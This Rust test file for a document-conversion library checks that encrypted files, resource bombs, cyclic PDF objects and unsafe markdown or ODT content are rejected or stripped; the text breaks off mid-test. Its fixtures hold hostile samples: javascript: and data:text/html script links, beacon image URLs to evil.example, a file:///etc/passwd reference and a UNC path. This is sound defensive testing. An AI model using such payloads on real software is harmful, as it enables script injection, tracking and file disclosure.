#![forbid(unsafe_code)]

use std::time::{Duration, Instant};

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use rocx_contracts::{EngineError, ImportWarningKind, ResourceLimits};
use rocx_io::hwpx::package::{HWPX_MIME, HWPX_ODF_MANIFEST_NS, HwpxWriteEntry, write_hwpx_zip};
use rocx_io::limits::{
    MAX_EPUB_CHAPTERS, MAX_MARKDOWN_BYTES, MAX_ODT_REPEAT_COUNT, MAX_ODT_SPACE_COUNT,
    MAX_PDF_FORM_DEPTH, MAX_RTF_NESTING_DEPTH,
};
use rocx_io::odt::package::{
    ODF_DRAW_NS, ODF_MANIFEST_NS, ODF_META_NS, ODF_OFFICE_NS, ODF_STYLE_NS, ODF_TABLE_NS,
    ODF_TEXT_NS, ODF_XLINK_NS, ODT_MIME, OdtWriteEntry, write_odt_zip,
};
use rocx_io::{
    CancellationToken, DocumentExporter, DocumentImporter, DocxCodec, DotxCodec, ExportContext,
    ExportOptions, FormatId, FormatRegistry, HwpxCodec, ImportOptions, IoError, MarkdownExporter,
    MarkdownImporter, OdtCodec, PdfExporter, PdfImporter, export_document_to_hwpx,
    export_document_to_markdown, export_document_to_odt, export_document_to_pdf,
    import_epub_to_package, import_html_to_package, import_hwpx_to_package,
    import_markdown_to_package, import_odt_to_package, import_pdf_to_docx, import_rtf_to_package,
};
use rocx_paint_ir::{MAX_IMAGE_DIMENSION_PX, MAX_RASTER_PIXELS};
use rocx_store::{
    NodeKind, OoxmlElement, OoxmlNode, OoxmlPackage, project_final_paragraph_text,
    validate_package_invariants,
};
use sha2::{Digest, Sha256};

const OLE2_MAGIC: &[u8] = &[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0x00, 0x00];

fn hex_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        use std::fmt::Write as _;
        let _ = write!(out, "{b:02X}");
    }
    out
}

fn collect_kind<'a>(root: &'a OoxmlElement, kind: NodeKind, out: &mut Vec<&'a OoxmlElement>) {
    if root.kind == kind {
        out.push(root);
    }
    for child in &root.children {
        if let OoxmlNode::Element(el) = child {
            collect_kind(el, kind, out);
        }
    }
}

fn build_classic_pdf(objects: &[&str], extra_trailer: &str) -> Vec<u8> {
    let mut pdf = Vec::from(b"%PDF-1.7\n%\xE2\xE3\xCF\xD3\n".as_slice());
    let mut offsets = Vec::with_capacity(objects.len());
    for (idx, body) in objects.iter().enumerate() {
        offsets.push(pdf.len());
        let num = idx + 1;
        pdf.extend_from_slice(format!("{num} 0 obj\n{body}\nendobj\n").as_bytes());
    }
    let xref_pos = pdf.len();
    let total = objects.len() + 1;
    pdf.extend_from_slice(format!("xref\n0 {total}\n0000000000 65535 f \r\n").as_bytes());
    for off in offsets {
        pdf.extend_from_slice(format!("{off:010} 00000 n \r\n").as_bytes());
    }
    pdf.extend_from_slice(
        format!(
            "trailer\n<< /Size {total} /Root 1 0 R {extra_trailer}>>\nstartxref\n{xref_pos}\n%%EOF\n"
        )
        .as_bytes(),
    );
    pdf
}

fn build_r5_empty_user_encrypt_dict() -> String {
    let salt = [0x11_u8; 8];
    let u_hash: [u8; 32] = Sha256::digest(salt).into();
    let mut u_entry = Vec::with_capacity(48);
    u_entry.extend_from_slice(&u_hash);
    u_entry.extend_from_slice(&salt);
    u_entry.extend_from_slice(&salt);
    let zero32 = hex_encode(&[0_u8; 32]);
    let zero48 = hex_encode(&[0_u8; 48]);
    let u_hex = hex_encode(&u_entry);
    format!(
        "<< /Filter /Standard /V 5 /R 5 /Length 256 /P -4 /O <{zero48}> /OE <{zero32}> /U <{u_hex}> /UE <{zero32}> /CF << /StdCF << /CFM /AESV3 /Length 32 >> >> /StmF /StdCF /StrF /StdCF >>"
    )
}

fn build_xref_stream_encrypted_pdf(force_fallback_startxref: bool) -> Vec<u8> {
    let encrypt_obj = build_r5_empty_user_encrypt_dict();
    let objects = [
        "<< /Type /Catalog /Pages 2 0 R >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>",
        encrypt_obj.as_str(),
    ];
    let mut pdf = Vec::from(b"%PDF-1.5\n".as_slice());
    let mut offsets = Vec::with_capacity(objects.len() + 1);
    for (idx, body) in objects.iter().enumerate() {
        offsets.push(u16::try_from(pdf.len()).expect("small pdf offset"));
        let num = idx + 1;
        pdf.extend_from_slice(format!("{num} 0 obj\n{body}\nendobj\n").as_bytes());
    }
    let xref_obj_num = objects.len() + 1;
    let xref_offset = pdf.len();
    offsets.push(u16::try_from(xref_offset).expect("small xref offset"));
    let total = offsets.len() + 1;
    let mut entries = Vec::with_capacity(total * 4);
    entries.extend_from_slice(&[0, 0, 0, 0]);
    for off in offsets {
        let [hi, lo] = off.to_be_bytes();
        entries.extend_from_slice(&[1, hi, lo, 0]);
    }
    let header = format!(
        "{xref_obj_num} 0 obj\n<< /Type /XRef /Size {total} /W [1 2 1] /Root 1 0 R /Encrypt 4 0 R /ID [<0011223344556677> <0011223344556677>] /Length {} >>\nstream\n",
        entries.len()
    );
    pdf.extend_from_slice(header.as_bytes());
    pdf.extend_from_slice(&entries);
    pdf.extend_from_slice(b"\nendstream\nendobj\n");
    let startxref = if force_fallback_startxref {
        999_999
    } else {
        xref_offset
    };
    pdf.extend_from_slice(format!("startxref\n{startxref}\n%%EOF\n").as_bytes());
    pdf
}

#[test]
fn rejects_encrypted_ole2_docx_and_dotx_with_encrypted_document_unsupported() {
    let opts = ImportOptions::default();
    for err in [
        DocumentImporter::import(&DocxCodec, OLE2_MAGIC, &opts).unwrap_err(),
        DocumentImporter::import(&DotxCodec, OLE2_MAGIC, &opts).unwrap_err(),
    ] {
        assert_eq!(
            err,
            IoError::Engine(EngineError::EncryptedDocumentUnsupported)
        );
        assert!(err.is_encrypted_document());
    }

    let registry = FormatRegistry::with_builtin_codecs();
    for ext in ["docx", "dotx"] {
        let err = registry
            .import_with_auto_detect(OLE2_MAGIC, Some(ext), None, &opts)
            .expect_err("registry must reject encrypted OLE2 container");
        assert_eq!(
            err,
            IoError::Engine(EngineError::EncryptedDocumentUnsupported)
        );
    }
}

#[test]
fn rejects_encrypted_pdfs_across_standard_xref_stream_and_fallback_trailers() {
    let opts = ImportOptions::default();

    // 1. Standard trailer with user-password /Encrypt
    let user_pwd_enc = format!(
        "<< /Filter /Standard /V 2 /R 3 /Length 128 /P -4 /O <{}> /U <{}> >>",
        "AA".repeat(32),
        "BB".repeat(32)
    );
    let user_pwd_pdf = build_classic_pdf(
        &[
            "<< /Type /Catalog /Pages 2 0 R >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>",
            &user_pwd_enc,
        ],
        "/Encrypt 4 0 R /ID [<0123456789ABCDEF> <0123456789ABCDEF>] ",
    );
    assert_eq!(
        import_pdf_to_docx(&user_pwd_pdf, &opts).unwrap_err(),
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    );

    // 2. XRef stream /Encrypt (both exact startxref and fallback startxref)
    for force_fallback in [false, true] {
        let xref_stm_pdf = build_xref_stream_encrypted_pdf(force_fallback);
        assert_eq!(
            import_pdf_to_docx(&xref_stm_pdf, &opts).unwrap_err(),
            IoError::Engine(EngineError::EncryptedDocumentUnsupported)
        );
    }

    // 3. Fallback trailer /Encrypt appended after malformed decoy xref
    let owner_enc = build_r5_empty_user_encrypt_dict();
    let mut fallback_pdf = Vec::from(b"%PDF-1.7\n".as_slice());
    let base_objs = [
        "<< /Type /Catalog /Pages 2 0 R >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>",
        &owner_enc,
    ];
    for (idx, body) in base_objs.iter().enumerate() {
        fallback_pdf.extend_from_slice(format!("{} 0 obj\n{body}\nendobj\n", idx + 1).as_bytes());
    }
    let xref_pos = fallback_pdf.len();
    fallback_pdf.extend_from_slice(
        b"xref\n0 4\n0000000000 65535 f \r\n0000000009 00000 n \r\ntrailer\n<< /Size 4 /Root 1 0 R >>\n",
    );
    fallback_pdf.extend_from_slice(
        b"<< /Root 1 0 R /Encrypt 4 0 R /ID [<0011223344556677> <0011223344556677>] >>\n",
    );
    fallback_pdf.extend_from_slice(format!("startxref\n{xref_pos}\n%%EOF\n").as_bytes());
    assert_eq!(
        import_pdf_to_docx(&fallback_pdf, &opts).unwrap_err(),
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    );
}

#[test]
fn markdown_bombs_trip_limit_exceeded_under_one_second() {
    let assert_limit_fast = |name: &str, input: &[u8], limits: ResourceLimits| {
        let started = Instant::now();
        let err = import_markdown_to_package(
            input,
            &ImportOptions {
                limits,
                ..ImportOptions::default()
            },
        )
        .expect_err("markdown bomb must return LimitExceeded");
        let elapsed = started.elapsed();
        assert!(
            matches!(err, IoError::LimitExceeded(_)),
            "{name}: expected LimitExceeded, got {err:?}"
        );
        assert!(
            elapsed < Duration::from_secs(1),
            "{name}: exceeded 1s budget ({elapsed:?})"
        );
    };

    // 1. max_markdown_elements bomb
    let elem_bomb = "# H\n\n".repeat(128);
    assert_limit_fast(
        "max_markdown_elements",
        elem_bomb.as_bytes(),
        ResourceLimits {
            max_markdown_elements: 16,
            ..ResourceLimits::DEFAULT
        },
    );

    // 2. max_markdown_list_items bomb
    let list_bomb = "- item\n".repeat(128);
    assert_limit_fast(
        "max_markdown_list_items",
        list_bomb.as_bytes(),
        ResourceLimits {
            max_markdown_list_items: 16,
            ..ResourceLimits::DEFAULT
        },
    );

    // 3. max_markdown_table_cells bomb
    let mut table_bomb = String::from("| A | B | C | D |\n| - | - | - | - |\n");
    for _ in 0..32 {
        table_bomb.push_str("| 1 | 2 | 3 | 4 |\n");
    }
    assert_limit_fast(
        "max_markdown_table_cells",
        table_bomb.as_bytes(),
        ResourceLimits {
            max_markdown_table_cells: 16,
            ..ResourceLimits::DEFAULT
        },
    );

    // 4. Huge code fence exceeding max_text_chars and input exceeding MAX_MARKDOWN_BYTES
    let fence_bomb = format!("```rust\n{}\n```\n", "x".repeat(8_192));
    assert_limit_fast(
        "huge_code_fence_text_budget",
        fence_bomb.as_bytes(),
        ResourceLimits {
            max_text_chars: 1_024,
            ..ResourceLimits::DEFAULT
        },
    );

    let max_bytes_bomb = vec![b'a'; MAX_MARKDOWN_BYTES + 1];
    assert_limit_fast(
        "max_markdown_bytes",
        &max_bytes_bomb,
        ResourceLimits::DEFAULT,
    );
}

#[test]
fn markdown_strips_unsafe_links_and_blocks_remote_or_local_image_urls() {
    let md = "\
Unsafe [js](javascript:alert(1)), [obf](java&#9;script:alert(2)), \
[vbs](vbscript:msgbox(1)), and [html](data:text/html,<script>alert(1)</script>).

Images ![https](https://evil.example/beacon.png) \
![http](http://evil.example/beacon.png) \
![file](file:///etc/passwd) \
![unc](\\\\evil-smb\\share\\secret.png).
";

    let started = Instant::now();
    let res = import_markdown_to_package(md.as_bytes(), &ImportOptions::default())
        .expect("sanitized markdown import succeeds offline");
    assert!(started.elapsed() < Duration::from_secs(1));
    res.package.validate_invariants().expect("valid package");
    assert!(
        res.package.raw_parts().is_empty(),
        "no remote/file/UNC image bytes may ever be fetched or embedded"
    );

    let doc_root = &res.package.main_part().root;
    let mut links = Vec::new();
    let mut drawings = Vec::new();
    let mut paras = Vec::new();
    collect_kind(doc_root, NodeKind::Hyperlink, &mut links);
    collect_kind(doc_root, NodeKind::Drawing, &mut drawings);
    collect_kind(doc_root, NodeKind::Paragraph, &mut paras);

    assert!(links.is_empty(), "all unsafe hyperlinks must be stripped");
    assert!(
        drawings.is_empty(),
        "all external/UNC/file images must be blocked"
    );

    let text: String = paras
        .iter()
        .map(|p| project_final_paragraph_text(p))
        .collect::<Vec<_>>()
        .join("\n");
    for label in ["js", "obf", "vbs", "html", "https", "http", "file", "unc"] {
        assert!(text.contains(label), "missing fallback text `{label}`");
    }

    let loss_warnings = res
        .warnings
        .iter()
        .filter(|w| w.kind == ImportWarningKind::Loss)
        .count();
    assert!(
        loss_warnings >= 8,
        "expected Loss warnings for 4 unsafe links + 4 external images, got {loss_warnings}"
    );
}

#[test]
fn hostile_pdfs_fail_cleanly_within_one_second_without_panics() {
    let assert_hostile_pdf_fails = |name: &str, bytes: &[u8]| {
        let started = Instant::now();
        let err = import_pdf_to_docx(bytes, &ImportOptions::default())
            .expect_err("hostile PDF must fail");
        let elapsed = started.elapsed();
        assert!(
            matches!(err, IoError::PdfImport(_) | IoError::LimitExceeded(_)),
            "{name}: unexpected error {err:?}"
        );
        assert!(
            elapsed < Duration::from_secs(1),
            "{name}: took too long ({elapsed:?})"
        );
    };

    // 1. Truncated / missing header and missing %%EOF
    assert_hostile_pdf_fails("missing_header", b"not-a-pdf");
    assert_hostile_pdf_fails("truncated_no_eof", b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog");

    // 2. Corrupted xref / invalid root reference
    let corrupted_xref = b"%PDF-1.7\n1 0 obj\n<< /Bad\nendobj\nxref\n0 2\nBAD_ENTRY\ntrailer\n<< /Size 2 /Root 99 0 R >>\nstartxref\n999999\n%%EOF\n";
    assert_hostile_pdf_fails("corrupted_xref", corrupted_xref);

    // 3. Cyclic Form XObject exceeding MAX_PDF_FORM_DEPTH
    let cyclic_pdf = build_classic_pdf(
        &[
            "<< /Type /Catalog /Pages 2 0 R >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /F1 4 0 R >> >> /Contents 5 0 R >>",
            "<< /Type /XObject /Subtype /Form /BBox [0 0 100 100] /Resources << /XObject << /F1 4 0 R >> >> /Length 6 >>\nstream\n/F1 Do\nendstream",
            "<< /Length 6 >>\nstream\n/F1 Do\nendstream",
        ],
        "",
    );
    assert!(matches!(
        import_pdf_to_docx(&cyclic_pdf, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));

    // Deep non-cyclic Form XObject chain exceeding MAX_PDF_FORM_DEPTH
    let depth = MAX_PDF_FORM_DEPTH + 1;
    let first_id = 5_usize;
    let mut deep_objs = vec![
        "<< /Type /Catalog /Pages 2 0 R >>".to_owned(),
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>".to_owned(),
        format!(
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /F0 {first_id} 0 R >> >> /Contents 4 0 R >>"
        ),
        "<< /Length 6 >>\nstream\n/F0 Do\nendstream".to_owned(),
    ];
    for i in 0..depth {
        let obj_num = first_id + i;
        if i + 1 < depth {
            let next_num = obj_num + 1;
            deep_objs.push(format!(
                "<< /Type /XObject /Subtype /Form /BBox [0 0 100 100] /Resources << /XObject << /FN {next_num} 0 R >> >> /Length 6 >>\nstream\n/FN Do\nendstream"
            ));
        } else {
            deep_objs.push(
                "<< /Type /XObject /Subtype /Form /BBox [0 0 100 100] /Length 0 >>\nstream\n\nendstream"
                    .to_owned(),
            );
        }
    }
    let deep_refs: Vec<&str> = deep_objs.iter().map(String::as_str).collect();
    let deep_pdf = build_classic_pdf(&deep_refs, "");
    assert!(matches!(
        import_pdf_to_docx(&deep_pdf, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));

    // 4. Oversized image XObject dimensions (> MAX_IMAGE_DIMENSION_PX) and pixels (> MAX_RASTER_PIXELS)
    let over_dim = MAX_IMAGE_DIMENSION_PX + 1;
    let over_dim_img = format!(
        "<< /Type /XObject /Subtype /Image /Width {over_dim} /Height 1 /ColorSpace /DeviceGray /BitsPerComponent 8 /Length 0 >>\nstream\n\nendstream"
    );
    let over_dim_pdf = build_classic_pdf(
        &[
            "<< /Type /Catalog /Pages 2 0 R >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Im1 4 0 R >> >> /Contents 5 0 R >>",
            &over_dim_img,
            "<< /Length 19 >>\nstream\n100 0 0 10 0 0 cm /Im1 Do\nendstream",
        ],
        "",
    );
    assert!(matches!(
        import_pdf_to_docx(&over_dim_pdf, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));

    // 12000 x 12000 = 144_000_000 > MAX_RASTER_PIXELS (134_217_728), each edge <= MAX_IMAGE_DIMENSION_PX
    const { assert!(12_000 <= MAX_IMAGE_DIMENSION_PX) };
    const { assert!(12_000_u64 * 12_000_u64 > MAX_RASTER_PIXELS) };
    let over_px_img = "<< /Type /XObject /Subtype /Image /Width 12000 /Height 12000 /ColorSpace /DeviceGray /BitsPerComponent 8 /Length 0 >>\nstream\n\nendstream";
    let over_px_pdf = build_classic_pdf(
        &[
            "<< /Type /Catalog /Pages 2 0 R >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Im1 4 0 R >> >> /Contents 5 0 R >>",
            over_px_img,
            "<< /Length 19 >>\nstream\n100 0 0 10 0 0 cm /Im1 Do\nendstream",
        ],
        "",
    );
    assert!(matches!(
        import_pdf_to_docx(&over_px_pdf, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));
}

#[test]
fn cancellation_token_aborts_every_builtin_codec_import_and_export() {
    let doc = OoxmlPackage::new_blank();
    let doc_bytes = doc.to_bytes().expect("blank docx");
    let tpl = OoxmlPackage::new_blank_template();
    let tpl_bytes = tpl.to_bytes().expect("blank dotx");
    let pdf_bytes = export_document_to_pdf(
        &ExportContext {
            package: &doc,
            layout: None,
            fonts: None,
        },
        &ExportOptions::default(),
    )
    .expect("blank pdf")
    .0;
    let odt_bytes = export_document_to_odt(
        &ExportContext {
            package: &doc,
            layout: None,
            fonts: None,
        },
        &ExportOptions::default(),
    )
    .expect("blank odt")
    .bytes;
    let hwpx_bytes = export_document_to_hwpx(
        &ExportContext {
            package: &doc,
            layout: None,
            fonts: None,
        },
        &ExportOptions::default(),
    )
    .expect("blank hwpx")
    .bytes;

    let cancelled = CancellationToken::new();
    cancelled.cancel();

    let import_opts = ImportOptions {
        cancel: cancelled.clone(),
        ..ImportOptions::default()
    };
    let export_opts = ExportOptions {
        cancel: cancelled,
        ..ExportOptions::default()
    };
    let doc_ctx = ExportContext {
        package: &doc,
        layout: None,
        fonts: None,
    };
    let tpl_ctx = ExportContext {
        package: &tpl,
        layout: None,
        fonts: None,
    };

    assert_eq!(
        DocumentImporter::import(&DocxCodec, &doc_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&DocxCodec, &doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentImporter::import(&DotxCodec, &tpl_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&DotxCodec, &tpl_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentImporter::import(&MarkdownImporter, b"# Cancel", &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        export_document_to_markdown(&doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&MarkdownExporter, &doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        export_document_to_pdf(&doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&PdfExporter, &doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentImporter::import(&PdfImporter, &pdf_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&OdtCodec, &doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        export_document_to_odt(&doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentImporter::import(&OdtCodec, &odt_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        import_odt_to_package(&odt_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentExporter::export(&HwpxCodec, &doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        export_document_to_hwpx(&doc_ctx, &export_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        DocumentImporter::import(&HwpxCodec, &hwpx_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );
    assert_eq!(
        import_hwpx_to_package(&hwpx_bytes, &import_opts).unwrap_err(),
        IoError::Cancelled
    );

    // Confirm data URL base64 import helper also does not leak or hang when cancelled
    let png_b64 = BASE64_STANDARD.encode([0x89, 0x50, 0x4E, 0x47]);
    let md_img = format!("![x](data:image/png;base64,{png_b64})");
    assert_eq!(
        import_markdown_to_package(md_img.as_bytes(), &import_opts).unwrap_err(),
        IoError::Cancelled
    );

    let registry = FormatRegistry::with_builtin_codecs();
    for format in [
        FormatId::Docx,
        FormatId::Dotx,
        FormatId::Doc,
        FormatId::Markdown,
        FormatId::Pdf,
        FormatId::Odt,
        FormatId::Fodt,
        FormatId::Hwpx,
        FormatId::Rtf,
        FormatId::PlainText,
        FormatId::Html,
        FormatId::Epub,
        FormatId::Wpd,
    ] {
        assert_eq!(
            registry
                .import_bytes(&format, &doc_bytes, &import_opts)
                .unwrap_err(),
            IoError::Cancelled
        );
        if registry.capabilities(&format).can_export {
            assert_eq!(
                registry
                    .export_bytes(&format, &doc_ctx, &export_opts)
                    .unwrap_err(),
                IoError::Cancelled
            );
        }
    }
}

fn build_raw_odt_zip(entries: &[(&str, &[u8], zip::CompressionMethod)]) -> Vec<u8> {
    use std::io::Write as _;
    let mut buf = std::io::Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut buf);
        for &(name, data, method) in entries {
            let opts = zip::write::SimpleFileOptions::default().compression_method(method);
            zw.start_file(name, opts).expect("start zip entry");
            zw.write_all(data).expect("write zip entry");
        }
        zw.finish().expect("finish zip");
    }
    buf.into_inner()
}

fn minimal_odt_with(styles_inner: &str, body_inner: &str, extra: &[OdtWriteEntry<'_>]) -> Vec<u8> {
    let styles = format!(
        r#"<office:document-styles xmlns:office="{ODF_OFFICE_NS}" xmlns:style="{ODF_STYLE_NS}" xmlns:text="{ODF_TEXT_NS}" xmlns:fo="urn:oasis:names:tc:xsl-fo-compatible:1.0" xmlns:table="{ODF_TABLE_NS}"><office:styles>{styles_inner}</office:styles></office:document-styles>"#
    );
    let content = format!(
        r#"<office:document-content xmlns:office="{ODF_OFFICE_NS}" xmlns:style="{ODF_STYLE_NS}" xmlns:text="{ODF_TEXT_NS}" xmlns:table="{ODF_TABLE_NS}" xmlns:draw="{ODF_DRAW_NS}" xmlns:xlink="{ODF_XLINK_NS}" xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0"><office:body><office:text>{body_inner}</office:text></office:body></office:document-content>"#
    );
    let mut entries = vec![
        OdtWriteEntry {
            path: "styles.xml",
            bytes: styles.as_bytes(),
            media_type: "text/xml",
        },
        OdtWriteEntry {
            path: "content.xml",
            bytes: content.as_bytes(),
            media_type: "text/xml",
        },
    ];
    entries.extend_from_slice(extra);
    write_odt_zip(
        &entries,
        &ResourceLimits::DEFAULT,
        &CancellationToken::new(),
    )
    .expect("build odt")
}

#[test]
fn odt_rejects_encrypted_manifest_and_ole2_inputs() {
    let manifest = format!(
        r#"<manifest:manifest xmlns:manifest="{ODF_MANIFEST_NS}" manifest:version="1.2"><manifest:file-entry manifest:full-path="/" manifest:media-type="{ODT_MIME}"/><manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"><manifest:encryption-data manifest:checksum-type="SHA256" manifest:checksum="abc"/></manifest:file-entry></manifest:manifest>"#
    );
    let enc_odt = build_raw_odt_zip(&[
        (
            "mimetype",
            ODT_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "content.xml",
            b"<office:document-content/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "META-INF/manifest.xml",
            manifest.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
    ]);
    let err =
        import_odt_to_package(&enc_odt, &ImportOptions::default()).expect_err("encrypted odt");
    assert!(matches!(
        err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    ));

    let ole2_err =
        import_odt_to_package(OLE2_MAGIC, &ImportOptions::default()).expect_err("ole2 as odt");
    assert!(matches!(
        ole2_err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    ));
    let auto_ole2_err = FormatRegistry::with_builtin_codecs()
        .import_with_auto_detect(OLE2_MAGIC, Some("odt"), None, &ImportOptions::default())
        .expect_err("auto-detect ole2 with odt extension");
    assert!(matches!(
        auto_ole2_err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    ));
}

#[test]
fn odt_enforces_uncompressed_zip_bomb_and_package_byte_limits() {
    let payload = vec![b' '; 64 * 1024];
    let odt = minimal_odt_with(
        "",
        "<text:p>Ok</text:p>",
        &[OdtWriteEntry {
            path: "Pictures/pad.png",
            bytes: &payload,
            media_type: "image/png",
        }],
    );
    let tight = ImportOptions {
        limits: ResourceLimits {
            max_package_bytes: 4096,
            ..ResourceLimits::DEFAULT
        },
        ..ImportOptions::default()
    };
    let err = import_odt_to_package(&odt, &tight).expect_err("size bomb cap");
    assert!(matches!(err, IoError::LimitExceeded(_)));
}

#[test]
fn odt_enforces_space_count_and_non_trailing_table_repeat_limits() {
    let over_space = MAX_ODT_SPACE_COUNT + 1;
    let bad_space_odt = minimal_odt_with(
        "",
        &format!(r#"<text:p>A<text:s text:c="{over_space}"/>B</text:p>"#),
        &[],
    );
    assert!(matches!(
        import_odt_to_package(&bad_space_odt, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));

    let over_rep = MAX_ODT_REPEAT_COUNT + 1;
    let bad_cols = minimal_odt_with(
        "",
        &format!(
            r#"<table:table><table:table-column table:number-columns-repeated="{over_rep}"/><table:table-column/><table:table-row><table:table-cell><text:p>X</text:p></table:table-cell></table:table-row></table:table>"#
        ),
        &[],
    );
    assert!(matches!(
        import_odt_to_package(&bad_cols, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));

    let bad_rows = minimal_odt_with(
        "",
        &format!(
            r#"<table:table><table:table-column/><table:table-row table:number-rows-repeated="{over_rep}"><table:table-cell><text:p/></table:table-cell></table:table-row><table:table-row><table:table-cell><text:p>Tail</text:p></table:table-cell></table:table-row></table:table>"#
        ),
        &[],
    );
    assert!(matches!(
        import_odt_to_package(&bad_rows, &ImportOptions::default()),
        Err(IoError::LimitExceeded(_))
    ));
}

#[test]
fn odt_caps_trailing_empty_repeated_table_columns_and_rows_with_truncated_warning() {
    for col_count in [1024usize, 16_384, 1_048_576] {
        let odt = minimal_odt_with(
            "",
            &format!(
                r#"<table:table>
                  <table:table-column/>
                  <table:table-column table:number-columns-repeated="{col_count}"/>
                  <table:table-row><table:table-cell><text:p>Cell</text:p></table:table-cell><table:table-cell table:number-columns-repeated="{col_count}"><text:p/></table:table-cell></table:table-row>
                </table:table>"#
            ),
            &[],
        );
        let res = import_odt_to_package(&odt, &ImportOptions::default())
            .expect("trailing empty column repeat must degrade safely");
        assert!(
            res.warnings
                .iter()
                .any(|w| w.kind == ImportWarningKind::Truncated),
            "expected Truncated warning for trailing column repeat count {col_count}"
        );
    }

    for row_count in [1024usize, 16_384, 1_048_576] {
        let odt = minimal_odt_with(
            "",
            &format!(
                r#"<table:table>
                  <table:table-column table:number-columns-repeated="64"/>
                  <table:table-row><table:table-cell><text:p>Cell</text:p></table:table-cell><table:table-cell table:number-columns-repeated="63"><text:p/></table:table-cell></table:table-row>
                  <table:table-row table:number-rows-repeated="{row_count}"><table:table-cell table:number-columns-repeated="64"><text:p/></table:table-cell></table:table-row>
                </table:table>"#
            ),
            &[],
        );
        let res = import_odt_to_package(&odt, &ImportOptions::default())
            .expect("trailing empty row repeat must degrade safely");
        assert!(
            res.warnings
                .iter()
                .any(|w| w.kind == ImportWarningKind::Truncated),
            "expected Truncated warning for trailing row repeat count {row_count}"
        );
        let saved = res.package.to_bytes().expect("resave trimmed docx");
        OoxmlPackage::from_bytes(&saved, &ResourceLimits::DEFAULT)
            .expect("reopen without inflate bomb");
    }
}

#[test]
fn odt_breaks_cyclic_parent_styles_without_hang_or_panic() {
    let styles = r##"
        <style:style style:name="CycA" style:family="paragraph" style:parent-style-name="CycB"><style:text-properties fo:color="#112233"/></style:style>
        <style:style style:name="CycB" style:family="paragraph" style:parent-style-name="CycA"><style:text-properties fo:font-weight="bold"/></style:style>
    "##;
    let odt = minimal_odt_with(
        styles,
        r#"<text:p text:style-name="CycA">Bounded</text:p>"#,
        &[],
    );
    let res =
        import_odt_to_package(&odt, &ImportOptions::default()).expect("cyclic styles handled");
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    assert!(
        paras
            .iter()
            .any(|p| project_final_paragraph_text(p).contains("Bounded"))
    );
}

#[test]
fn odt_neutralizes_external_images_zip_path_traversal_and_unsafe_hyperlinks() {
    let body = r#"
        <text:p>SafeStart</text:p>
        <text:p><draw:frame text:anchor-type="as-char" svg:width="1in" svg:height="1in"><draw:image xlink:href="https://evil.example/track.png"/></draw:frame></text:p>
        <text:p><text:a xlink:href="javascript:alert(1)">BadLink</text:a></text:p>
    "#;
    let content = format!(
